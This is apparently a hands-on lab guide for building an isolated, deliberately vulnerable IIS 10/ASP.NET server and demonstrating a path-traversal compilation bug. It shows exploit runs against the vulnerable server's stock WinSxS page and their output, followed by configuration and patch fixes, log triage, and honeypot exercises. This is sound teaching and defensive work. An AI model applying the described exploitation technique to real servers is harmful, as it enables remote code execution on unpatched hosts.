# Lab guide — building a NemesIIS range and proving the bug

Time: 45 min unattended build, 90–120 min of exercises.
You need: a Linux host with KVM (VT-x/AMD-V), ~10 GB free disk, 8 GB RAM,
and the Windows Server 2022 evaluation ISO.

> **Safety.** This VM is intentionally vulnerable. It runs on a host-only /
> user-mode network with one forwarded port bound to 127.0.0.1. Do not put it
> on a bridged interface, do not forward port 80 to the internet, and do not
> reuse the ISO, the disk or the config anywhere real. Snapshot the clean
> state before you exploit it.

Everything in §1–§4 below was executed against a real VM while writing this
guide; the outputs are the actual ones, not illustrations.

---

## 0. What you are building

```
host (Linux)                                VM (Windows Server 2022)
┌──────────────────────┐                   ┌──────────────────────────────┐
│ 127.0.0.1:8080 ──────┼── user-mode net ──┤ IIS 10 + ASP.NET 4.8 (4.8.04161)
│ lab_poc.py           │                   │ Default Web Site, C:\inetpub\wwwroot
│ triage_iis_logs.py   │                   │ web.config targetFramework="4.5"
│ (no route inbound)   │                   │ C:\Windows\WinSxS\...\default.aspx
└──────────────────────┘                   └──────────────────────────────┘
```

Two target surfaces, but only one of them works on a default install:

1. **`C:\Windows\WinSxS\x86_netfx4-aspnet_webadmin_*/default.aspx`** — a page
   that ships with every Windows install and that you did **not** put there.
   Exploited with the `stock` technique. **Verified working** (§2.1).
2. **`/v.aspx`** — a page you wrote that compiles as VB. The naive `page`
   technique is blocked by the default URL length limit on this layout
   (§2.3 explains exactly why, and why that is the interesting part).

That asymmetry is the lab's central lesson: the "simple" public variant is
fragile, while the cookieless+colon route is universal — which is why the
9.8 was justified.

---

## 1. Build the VM

### 1.1 Get the media

Windows Server 2022 evaluation (180 days, no key), Microsoft Evaluation
Center: <https://www.microsoft.com/en-us/evalcenter/download-windows-server-2022>

Direct link used for this build (build 20348.169, August 2021 — and therefore
vulnerable to a December 2026 CVE):

```
https://software-static.download.prss.microsoft.com/sg/download/888969d5-f34g-4e03-ac9d-1f9786c66749/SERVER_EVAL_x64FRE_en-us.iso
```

Verify before use — the file is 5,044,094,976 bytes:

```bash
md5sum SERVER_EVAL_x64FRE_en-us.iso
# e7908933449613edc97e1b11180429d1
```

### 1.2 Build and boot

```bash
cd lab/vm
./build-tools-iso.sh                 # packs autounattend.xml + setup.ps1
./run-lab-vm.sh /path/to/server2022.iso
```

`run-lab-vm.sh` creates a 40 GB qcow2, boots the ISO on BIOS (SeaBIOS) with
the tools ISO as a second CD-ROM. Setup finds `Autounattend.xml`, partitions
the disk, installs Standard (Desktop Experience), creates `Administrator`
(password in `autounattend.xml`), auto-logs-on and runs `setup.ps1`.

Watch it headless:

```bash
echo 'screendump /tmp/vm.ppm' | nc -U /tmp/nemeslab-monitor.sock
python3 -c "from PIL import Image; Image.open('/tmp/vm.ppm').save('/tmp/vm.png')"
```

Build timings measured on a 4 vCPU / 6 GB KVM guest: setup 12 min, OOBE 1 min,
feature install 4 min. Done when this returns a file:

```bash
curl -s http://127.0.0.1:8080/lab-report.txt
```

If you want a console, `run-lab-vm.sh <iso> --gui` puts VNC on
`127.0.0.1:5900`; without it you can still type into the guest through the
QEMU monitor (`sendkey`), which is how the verification screenshots in this
guide were produced.

### 1.3 What setup.ps1 does, and why each piece matters

| Action | Why the lab needs it |
|---|---|
| `Install-WindowsFeature Web-Server, Web-Asp-Net45, Web-ISAPI-*, NET-Framework-45-ASPNET` | The bug is in the ASP.NET runtime compilation pipeline; stock IIS without the ASP.NET feature cannot compile pages at all |
| `web.config` with `<httpRuntime targetFramework="4.5"/>` and `<compilation targetFramework="4.5"/>` | Turns on `Switch.System.IO.UseLegacyPathHandling`, i.e. `...` → `..`. Targeting 4.6.2+ removes the vulnerability *without a patch* |
| `v.aspx` written with `<%@ Page Language="VB" %>` | The `page` variant needs a page that compiles as VB |
| Windows Update disabled | The patch exists; we want the pre-patch state |
| Mirror of `C:\inetpub\logs\LogFiles` into the web root | Lets the host pull real IIS logs over HTTP for the detection exercise |

What is **not** configured: no custom error pages, no URL rewrite, no WAF, no
`maxUrlLength` change. The exploit path assumes defaults, because defaults are
what is exploitable.

### 1.4 Read the target report (actual output)

```bash
curl -s http://127.0.0.1:8080/lab-report.txt
```

```
os=Microsoft Windows Server 2022 Standard Evaluation
dotnet_framework=4.8.04161
hostname=NEMESLAB
generated=2026-12-23T08:50:28.6913471+00:00

candidate WinSxS web-admin pages (DCS = first four bytes are DCS\x01):
amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f  size=1644  magic=DCS.
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515  size=1644  magic=DCS.
```

Use the `x86_` name for the exploit (the 32-bit page is the one the blog's
request targets; the `amd64_` twin works the same way).

`magic=DCS.` means the file is DCS-compressed and will be handed to the VB
compiler as page text — that is what makes it a usable landing page. A
`magic=` that is not `DCS` means a plain C# page, which this chain cannot use.

**Why the directory name cannot be guessed:** the trailing hash is a
component-store hash. It changes only when the .NET Framework servicing stack
changes — a handful of times in eight years. Attackers ship a list; you just
enumerated yours.

---

## 2. Exploit it (check-only PoC)

The course PoC is deliberately narrow: it proves code execution and reads the
worker identity. No command channel, no file writes, no persistence. A full
public exploit exists (case study §12) — the point here is the chain, not a
toolkit.

### 2.1 The working request — stock technique

```bash
cd lab/poc
python3 lab_poc.py stock --target http://127.0.0.1:8080 \
  --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
```

Actual result on the build above:

```
[*] stock technique against http://127.0.0.1:8080
[*] nonce: lab3ecea1
[<] HTTP/1.1 200 OK
[<] x-aspnet-version: 4.0.30319
[<] x-powered-by: ASP.NET
[<] server: Microsoft-IIS/10.0
[+] EXPLOITED - attacker VB executed in w3wp.exe
[+] identity: NEMESIIS-LAB:lab3ecea1:NEMESLAB:DefaultAppPool
exit=0
```

Raw response (chunked, marker in the body):

```
HTTP/1.1 200 OK
Cache-Control: private
Transfer-Encoding: chunked
Content-Type: text/html; charset=utf-8
Server: Microsoft-IIS/10.0
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET

2d
NEMESIIS-LAB:lab3ecea1:NEMESLAB:DefaultAppPool
0
```

What happened: a 218-character VB program the server never received as a file
was compiled by `vbc.exe`, loaded into `w3wp.exe`, and executed as
`DefaultAppPool` — before ASP.NET threw its `Cannot use a leading .. to exit
above the top directory` exception. `v.aspx` was never touched; delete the
site's files and the request still works.

### 2.2 Why the second run fails (and why that matters)

Run the same command twice with the same nonce and you get `500` and no
marker: `Shared Sub New` is a type initialiser, and the type is cached per
virtual path after the first compile. Every run therefore needs a new nonce —
`lab_poc.py` uses a random one unless you pin it with `--nonce`.

This is also why real attackers put a random token in the file name and why
`App_Web_*.dll` timestamps are such a good detection signal.

### 2.3 The `page` variant, and why it fails here (this is the lesson)

```bash
python3 lab_poc.py page --target http://127.0.0.1:8080 --page /v.aspx
```

Result on this build: `400 Bad Request`, no marker. The reason is in the
guest's Application event log:

```
Event code: 3005
Exception type: HttpException
Exception message: The length of the URL for this request exceeds the
  configured maxUrlLength value.
   at System.Web.HttpRequest.ValidateInputIfRequiredByConfig()
   at System.Web.HttpApplication.PipelineStepManager.ValidateHelper(...)
Request path: /AAAA...”,1) #If P=0 End Sub Shared Sub New ...
```

The plain variant has to satisfy two contradictory constraints on a default
site:

* the **physical path** must exceed 259 characters so that
  `IsSuspiciousPhysicalPath` falls back to its weak `\..`-only check, and
* the **URL** must stay inside the default `maxUrlLength` of 260 characters.

With the web root at `C:\inetpub\wwwroot` (18 characters) and a 218-character
payload, the URL limit trips first. The published simpler PoC therefore only
works on deeper web roots — WSUS (`C:\Program Files\Update Services\
WebServices\ClientWebService`) is the usual target — or on servers where an
administrator raised `maxUrlLength`.

The `stock` route sidesteps both checks at once (the colon forces the weak
branch; the path-info tail reduces `Request.Path` to `/`), which is exactly
why it works on a stock server with no application at all. **Exercise:**
explain, from the two constraints above, why raising `maxUrlLength` *and*
padding to 250 characters is a necessary pair, then try it (`--cookieless` is a
third variant to explore; it returned 404 on this layout in every depth
tested, so the path-info arithmetic is left as the harder exercise).

### 2.4 See the request before you send it

```bash
python3 lab_poc.py stock --target http://127.0.0.1:8080 --winsxs <dir> --dry-run
```

Print it, then label each fragment against the anatomy table in the case
study (§4). That labelling is exercise 1.

### 2.5 Confirm it is execution, not reflection

Change the injected VB (e.g. add your student number to the marker) and watch
the response change; a reflected path cannot do that. On the guest:

```powershell
Get-ChildItem "$env:SystemRoot\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files" -Recurse -Filter App_Web_*.dll |
  Sort-Object LastWriteTime -Descending | Select-Object -First 5 Name, LastWriteTime
Get-WinEvent -LogName Application -MaxEvents 20 | Where-Object { $_.Message -match 'compil' }
```

---

## 3. Remove the vulnerability without patching (verified)

The bug is a configuration choice as much as a code defect. On the guest:

```powershell
$p='C:\inetpub\wwwroot\web.config'
(Get-Content $p -Raw) -replace 'targetFramework="4\.5"','targetFramework="4.6.2"' | Set-Content $p -Encoding UTF8
iisreset /noforce
```

Re-run §2.1. Actual result:

```
[<] HTTP/1.1 404 Not Found
[ ] no marker returned
```

The traversal no longer resolves, because `...` is just a file name again.
Revert to `4.5`, `iisreset`, re-run: `200` and the marker are back. (Both
directions were tested on the same VM, same WinSxS directory.)

Now do the real fix and compare:

```powershell
# December 8, 2026 .NET Framework update for Server 2022 (3.5 & 4.8): KB5137287
# Server 2022 with 4.8.1: KB5137284 | Server 2025: KB5137282
# Server 2016: KB5137295 | Windows 10 22H2: KB5137288
wusa.exe C:\path\windows10.0-kb5137287-x64.msu /quiet /norestart
shutdown /r /t 0
```

The reboot is not optional: `iisreset` leaves the vulnerable code loaded in
the worker process. Students who only recycle the app pool and re-test still
see the marker — stage that deliberately, it is the lesson.

---

## 4. Detection exercise with real logs

`setup.ps1` mirrors IIS logs into the web root. On this build the log for the
day is `u_ex261223.log`; `.log` was not served from the mirrored directory
(`404`), so copy it to a `.txt` name and fetch that:

```powershell
Copy-Item 'C:\inetpub\logs\LogFiles\W3SVC1\u_ex261223.log' 'C:\inetpub\wwwroot\iislog.txt' -Force
```

```bash
curl -s http://127.0.0.1:8080/iislog.txt -o iislog.txt
python3 ../detection/triage_iis_logs.py iislog.txt
```

Actual output (trimmed):

```
parsed 25 requests, 17 at or above 'suspicious'

timestamp            source        status score  verdict / indicators
2026-12-23T08:51:47  10.0.2.2         200    17  exploit-attempt: triple_dot,backslash_dotdot,
                                                winsxs_page,pragma_breakout,vb_payload,long_path
2026-12-23T08:51:47  10.0.2.2         500    17  exploit-attempt: ...
2026-12-23T08:51:47  10.0.2.2         404    11  exploit-attempt: triple_dot,... (page/cookieless attempts)
```

Two things to notice in your own data:

1. **`200` on a WinSxS path with `time-taken` 514 ms** is the successful
   exploit (compilation costs hundreds of milliseconds). The same path with
   `time-taken` 4 ms and status `500` is the cached-page replay from §2.2.
2. **The log parser hazard.** IIS writes the decoded path, so a payload
   containing U+2028 puts a Unicode line separator inside `cs-uri-stem`.
   Python's `splitlines()`, `str.split()` and many log shippers treat U+2028
   as a line break, which shreds the record and shifts every later field —
   the source IP ends up in the URI column. `triage_iis_logs.py` reads bytes
   and splits only on `\r\n`/`\n` for this reason. A naive SIEM parser is
   exactly what an attacker wants you to use.

Then run the Sigma rule against a process feed (Sysmon on the guest) and the
Suricata rules against a pcap (`tcpdump -i any port 8080 -w nemesiis.pcap`
on the host while replaying).

A trimmed real capture is in
[`../detection/sample-iis-log-real.txt`](../detection/sample-iis-log-real.txt).

---

## 5. Honeypot exercise

Deploy [`../honeypot/nemesiis_honeypot.py`](../honeypot/nemesiis_honeypot.py)
on a separate isolated VM or a throwaway VPS and replay your PoC traffic at
it. The sensor fakes the vulnerable response without executing anything and
records the whole request — including what IIS logs throw away.

Discussion: your lab VM and the honeypot send near-identical responses to a
scanner. One is a compromised host, one is a sensor. What distinguishes them
operationally, and what would you have to log to tell them apart if you were
the attacker?

---

## 6. Troubleshooting (observed)

| Symptom | Cause | Fix |
|---|---|---|
| `400 Invalid URL` / "exceeds the configured maxUrlLength" | URL (path) longer than 260 at default settings | use `stock`, or a deeper web root, or raise `maxUrlLength` deliberately |
| `404` after hardening | `targetFramework` ≥ 4.6.2 — this is the fix working | expected; revert to re-exploit |
| `500` and no marker, same nonce as an earlier run | page type already compiled, `Shared Sub New` runs once | new run (random nonce) or `--nonce` a fresh value |
| `200` but empty body | success on the stock route before the exception; check headers too | inspect raw response |
| Nothing on 8080 | still installing, or IIS feature not installed | `curl /lab-report.txt`, then `C:\lab-setup.log` |
| `/logs/u_ex*.log` → 404 | `.log` not served from the mirrored directory | copy to a `.txt` name in `wwwroot` (as in §4) |
| Guest console at "Press any key" | you booted the ISO with an empty disk | the tools ISO must be attached (it carries `autounattend.xml`) |

---

## 7. Worksheet

Submit a short report with:

1. **Build evidence** — `lab-report.txt`, the WinSxS directory you used, and
   one sentence on what the DCS magic bytes mean (`10%`).
2. **Exploit evidence** — the successful `stock` run (request + response +
   identity), plus one paragraph on why a stock server with no application
   files is the more serious case (`25%`).
3. **Anatomy** — the request annotated fragment by fragment, in your own words
   (`20%`).
4. **Control test** — `200` → `404` → `200` results for the
   `targetFramework` change, plus a sentence on why the reboot is required for
   the patch but not for the config change (`20%`).
5. **Detection** — your triage output on the VM's own log, the two timing
   signals in §4, one false positive you would expect, and the Sigma/Suricata
   rule you would deploy (`15%`).
6. **Reflection** — 200 words: a logic bug, in 2026, exploitable with one GET.
   Why did it survive, and what does its shape imply for detection strategy?
   (`10%`)

---

## 8. Teardown

```bash
echo 'system_powerdown' | nc -U /tmp/nemeslab-monitor.sock
echo 'quit' | nc -U /tmp/nemeslab-monitor.sock
rm -f nemeslab.qcow2 tools.iso
```

Do not keep the disk image "for later". A vulnerable IIS disk on a laptop is
how lab ranges end up on the internet.
